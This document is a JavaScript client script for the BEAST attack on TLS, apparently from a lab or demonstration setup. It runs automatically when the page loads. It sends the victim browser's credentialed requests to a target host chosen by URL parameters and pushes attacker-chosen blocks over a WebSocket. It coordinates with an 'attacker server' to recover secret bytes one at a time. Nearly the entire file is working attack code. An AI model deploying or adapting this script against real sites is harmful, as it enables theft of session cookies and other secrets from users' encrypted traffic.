let attackRunning = false;
let wsConnection = null;
let requestCount = 0;
let autoStarted = false;

const ATTACKER_SERVER = window.location.origin;
const ATTACK_DELAY = 100;

const query = new URLSearchParams(window.location.search);
const TARGET_HOST = query.get('target') || window.location.hostname;
const TARGET_PORT = query.get('port') || '443';
const TARGET_ENDPOINT = query.get('endpoint') || '/dashboard';

// Early log to confirm script is loading
console.log('[SCRIPT LOADED] BEAST Attack Client Script');
console.log('[CONFIG] ATTACKER_SERVER:', ATTACKER_SERVER);
console.log('[CONFIG] TARGET_HOST:', TARGET_HOST);
console.log('[CONFIG] TARGET_PORT:', TARGET_PORT);
console.log('[CONFIG] TARGET_ENDPOINT:', TARGET_ENDPOINT);

// Visual indicator that script loaded
try {
    const statusContainer = document.getElementById('status-container');
    const logsDiv = document.getElementById('logs');
    
    if (statusContainer) {
        statusContainer.innerHTML = '<div style="padding:20px;">' +
            '<p style="margin: 0 0 10px 0; font-weight: bold;">[SCRIPT LOADED] BEAST Attack running in background...</p>' +
            '<p style="margin: 5px 0;">Server: ' + ATTACKER_SERVER + '</p>' +
            '<p style="margin: 5px 0;">Target: ' + TARGET_HOST + ':' + TARGET_PORT + TARGET_ENDPOINT + '</p>' +
            '</div>' +
            '<div id="logs" style="background: #fff; border: 1px solid #ccc; padding: 10px; margin: 0 20px; height: 300px; overflow-y: auto; white-space: pre-wrap; font-size: 11px; color: #333;"></div>' +
            '<p style="padding: 0 20px; margin-top: 10px; color: #999; font-size: 12px;">Logs appear below...</p>';
    }
} catch (error) {
    console.error('[INIT] Error setting up UI:', error);
}

// Log initial message to show logs are working
setTimeout(() => {
    log('Script initialized, waiting for auto-start...', 'info');
}, 100);

// ============================================================================
// Logging Functions
// ============================================================================

function log(message, type = 'info') {
    const timestamp = new Date().toLocaleTimeString();
    const logMsg = `[${timestamp}] ${message}`;
    
    console.log(`[${type.toUpperCase()}] ${logMsg}`);
    
    // Display on page
    const logsContainer = document.getElementById('logs');
    if (logsContainer) {
        const line = logMsg + '\n';
        logsContainer.textContent += line;
        logsContainer.scrollTop = logsContainer.scrollHeight;
    }
    
    // Store in localStorage for recovery
    try {
        let logs = JSON.parse(localStorage.getItem('beast_logs') || '[]');
        logs.push({ time: timestamp, type, message });
        if (logs.length > 100) logs = logs.slice(-100);
        localStorage.setItem('beast_logs', JSON.stringify(logs));
    } catch (e) {
        // Ignore localStorage errors
    }
    
    const logContainer = document.getElementById('logContainer');
    if (logContainer) {
        const entry = document.createElement('div');
        entry.className = `log-entry log-${type}`;
        entry.textContent = logMsg;
        logContainer.appendChild(entry);
        logContainer.scrollTop = logContainer.scrollHeight;
    }
}

function updateStatus(text) {
    const elem = document.getElementById('statusText');
    if (elem) {
        elem.textContent = text;
    }
}

function updateRecoveredData(data) {
    const elem = document.getElementById('recoveredData');
    if (!elem) {
        return;
    }

    if (data) {
        elem.innerHTML = `<strong>Recovered:</strong> <code>${data}</code>`;
    } else {
        elem.innerHTML = '';
    }
}

// ============================================================================
// Attack Control Functions
// ============================================================================

async function startAttack() {
    if (attackRunning) {
        log('Attack already running', 'error');
        return;
    }
    
    console.log('[startAttack] Begin');
    log('Starting BEAST attack...', 'info');
    updateStatus('Attack in progress...');
    
    updateButtonState(true);
    
    try {
        // Notify attacker server to start monitoring
        console.log('[startAttack] Fetching /start_attack from', ATTACKER_SERVER);
        const response = await fetch(`${ATTACKER_SERVER}/start_attack`, {
            method: 'POST'
        });
        
        console.log('[startAttack] Response status:', response.status);
        
        if (!response.ok) {
            throw new Error(`HTTP ${response.status}`);
        }
        
        log('Attack started on server', 'success');
        
        attackRunning = true;
        requestCount = 0;
        
        console.log('[startAttack] Starting attack loop...');
        await runAttackLoop();
        
    } catch (error) {
        console.error('[startAttack] Error:', error);
        log(`Error starting attack: ${error.message}`, 'error');
        stopAttack();
    }
}

async function stopAttack() {
    const wasRunning = attackRunning;
    
    log('Stopping attack...', 'info');
    attackRunning = false;
    
    // Close WebSocket
    if (wsConnection) {
        wsConnection.close();
        wsConnection = null;
    }
    
    // Notify server
    try {
        await fetch(`${ATTACKER_SERVER}/stop_attack`, {
            method: 'POST'
        });
    } catch (error) {
        log(`Error stopping attack: ${error.message}`, 'error');
    }
    
    updateButtonState(false);
    updateStatus('Attack stopped');

    if (wasRunning) {
        log('Attack stopped', 'success');
    }
}

async function resetAttack() {
    if (attackRunning) {
        await stopAttack();
    }
    
    log('Resetting attack state...', 'info');
    
    try {
        await fetch(`${ATTACKER_SERVER}/reset`, {
            method: 'POST'
        });
        
        const logContainer = document.getElementById('logContainer');
        if (logContainer) {
            logContainer.innerHTML = '<div class="log-entry">Ready for new attack...</div>';
        }
        
        updateRecoveredData(null);
        updateStatus('Ready to attack');
        requestCount = 0;
        
        log('Reset complete', 'success');
        
    } catch (error) {
        log(`Error resetting: ${error.message}`, 'error');
    }
}

// ============================================================================
// Attack Loop
// ============================================================================

async function runAttackLoop() {
    console.log('[runAttackLoop] Enter');
    log('Initializing attack loop...', 'info');

    while (attackRunning) {
        console.log('[runAttackLoop] Starting byte guess cycle');
        await prepareByteGuess();
        await reconnectWebSocket();
        log('Starting guess loop for current byte', 'info');

        let found = false;
        while (attackRunning && !found) {
            console.log('[runAttackLoop] Sending next block...');
            const result = await sendNextBlock();
            found = Boolean(result.found);
            requestCount++;

            if (requestCount % 10 === 0 || found) {
                const status = await checkStatus();
                if (status && status.is_running === false) {
                    log('Server marked attack as completed', 'success');
                    await stopAttack();
                    return;
                }
            }

            if (!found) {
                await sleep(ATTACK_DELAY);
            }
        }

        closeWebSocket();

        if (found) {
            log('Found matching byte, moving to next byte', 'success');
        }
    }
    console.log('[runAttackLoop] Exit');
}

// ============================================================================
// Helper Functions
// ============================================================================

async function getPadding() {
    try {
        const response = await fetch(`${ATTACKER_SERVER}/get_pad`);
        if (!response.ok) {
            throw new Error('Failed to get padding');
        }
        
        const data = await response.json();
        return data.pad;
        
    } catch (error) {
        log(`Error getting padding: ${error.message}`, 'error');
        return null;
    }
}

async function prepareByteGuess() {
    const pad = await getPadding();
    if (pad === null || pad === undefined) {
        throw new Error('Failed to get padding');
    }

    log(`Got padding (${pad.length} bytes)`, 'info');

    const targetUrl = `https://${TARGET_HOST}:${TARGET_PORT}${TARGET_ENDPOINT}?pad=${encodeURIComponent(pad)}`;
    log(`Priming target with: ${targetUrl}`, 'info');

    await fetch(targetUrl, {
        method: 'GET',
        credentials: 'include',
        mode: 'no-cors'
    });

    const ack = await fetch(`${ATTACKER_SERVER}/confirm_pad`, {
        method: 'POST'
    });

    if (!ack.ok) {
        const data = await safeJson(ack);
        throw new Error(data.error || 'confirm_pad failed');
    }
}

async function sendNextBlock() {
    try {
        const response = await fetch(`${ATTACKER_SERVER}/get_next`);
        if (!response.ok) {
            const data = await safeJson(response);
            throw new Error(data.error || 'Failed to get next block');
        }
        
        const data = await response.json();
        const nextBase64 = data.next;
        
        const rawBytes = base64ToBytes(nextBase64);

        if (wsConnection && wsConnection.readyState === WebSocket.OPEN) {
            sendWebSocketFrame(wsConnection, rawBytes);
        } else {
            throw new Error('WebSocket not connected');
        }

        const ack = await fetch(`${ATTACKER_SERVER}/confirm_next`, {
            method: 'POST'
        });

        if (!ack.ok) {
            const ackErr = await safeJson(ack);
            throw new Error(ackErr.error || 'confirm_next failed');
        }

        return await ack.json();
        
    } catch (error) {
        log(`Error sending block: ${error.message}`, 'error');
        throw error;
    }
}

async function checkStatus() {
    try {
        const response = await fetch(`${ATTACKER_SERVER}/status`);
        if (!response.ok) {
            return;
        }
        
        const data = await response.json();
        
        if (data.num_bytes > 0) {
            log(`Recovered ${data.num_bytes} bytes: ${data.recovered_bytes}`, 'success');
            updateRecoveredData(data.recovered_bytes);
        }
        
        updateStatus(`Attack running... (${requestCount} requests, ${data.num_bytes} bytes recovered)`);
        return data;
        
    } catch (error) {
        return null;
    }
}

async function ensureWebSocket() {
    if (wsConnection && wsConnection.readyState === WebSocket.OPEN) {
        return;
    }

    const wsUrl = `wss://${TARGET_HOST}:${TARGET_PORT}/beast`;
    log(`Connecting to WebSocket: ${wsUrl}`, 'info');
    wsConnection = await connectWebSocket(wsUrl);
    log('WebSocket connected', 'success');
}

async function reconnectWebSocket() {
    closeWebSocket();
    await ensureWebSocket();
}

function closeWebSocket() {
    if (wsConnection) {
        try {
            wsConnection.close();
        } catch {
            // Ignore close errors
        }
        wsConnection = null;
    }
}

function connectWebSocket(url) {
    return new Promise((resolve, reject) => {
        try {
            const ws = new WebSocket(url);
            
            ws.onopen = () => {
                resolve(ws);
            };
            
            ws.onerror = (error) => {
                reject(new Error('WebSocket error'));
            };
            
            ws.onclose = () => {
                log('WebSocket closed', 'info');
            };
            
            ws.onmessage = (event) => {
                // Handle responses from target server
                log(`WS response: ${event.data}`, 'info');
            };
            
            // Timeout after 5 seconds
            setTimeout(() => {
                if (ws.readyState !== WebSocket.OPEN) {
                    reject(new Error('WebSocket connection timeout'));
                }
            }, 5000);
            
        } catch (error) {
            reject(error);
        }
    });
}

function sendWebSocketFrame(ws, rawBytes) {
    try {
        ws.send(rawBytes);
        
    } catch (error) {
        log(`Error sending WebSocket frame: ${error.message}`, 'error');
        throw error;
    }
}

// ============================================================================
// Utility Functions
// ============================================================================

function base64ToBytes(base64) {
    const binString = atob(base64);
    const bytes = new Uint8Array(binString.length);
    
    for (let i = 0; i < binString.length; i++) {
        bytes[i] = binString.charCodeAt(i);
    }
    
    return bytes;
}

function bytesToHex(bytes) {
    return Array.from(bytes)
        .map(b => b.toString(16).padStart(2, '0'))
        .join('');
}

function bytesToString(bytes) {
    return new TextDecoder().decode(bytes);
}

function sleep(ms) {
    return new Promise((resolve) => setTimeout(resolve, ms));
}

function updateButtonState(isRunning) {
    const btnStart = document.getElementById('btnStart');
    const btnStop = document.getElementById('btnStop');

    if (btnStart) {
        btnStart.disabled = isRunning;
    }
    if (btnStop) {
        btnStop.disabled = !isRunning;
    }
}

async function safeJson(response) {
    try {
        return await response.json();
    } catch {
        return {};
    }
}

// ============================================================================
// Initialize
// ============================================================================

function autoStartAttack() {
    if (autoStarted) {
        console.log('[autoStartAttack] Already auto-started, skipping');
        return;
    }
    autoStarted = true;

    try {
        console.log('[autoStartAttack] Triggering now');
        log('BEAST Attack Client loaded', 'success');
        log(`Target: ${TARGET_HOST}:${TARGET_PORT}${TARGET_ENDPOINT}`, 'info');

        console.log('[autoStartAttack] Calling startAttack()...');
        startAttack().catch((error) => {
            console.error('[autoStartAttack] startAttack failed:', error);
            log(`Auto start failed: ${error.message}`, 'error');
            stopAttack();
        });
    } catch (error) {
        console.error('[autoStartAttack] Exception:', error);
        log(`Auto start exception: ${error.message}`, 'error');
    }
}

if (document.readyState === 'complete' || document.readyState === 'interactive') {
    console.log('[INIT] Document ready state:', document.readyState, '-> calling autoStartAttack immediately');
    autoStartAttack();
} else {
    console.log('[INIT] Document ready state:', document.readyState, '-> waiting for DOMContentLoaded');
    document.addEventListener('DOMContentLoaded', autoStartAttack, { once: true });
    window.addEventListener('load', autoStartAttack, { once: true });
}

// Export functions for HTML onclick handlers
window.startAttack = startAttack;
window.stopAttack = stopAttack;
window.resetAttack = resetAttack;
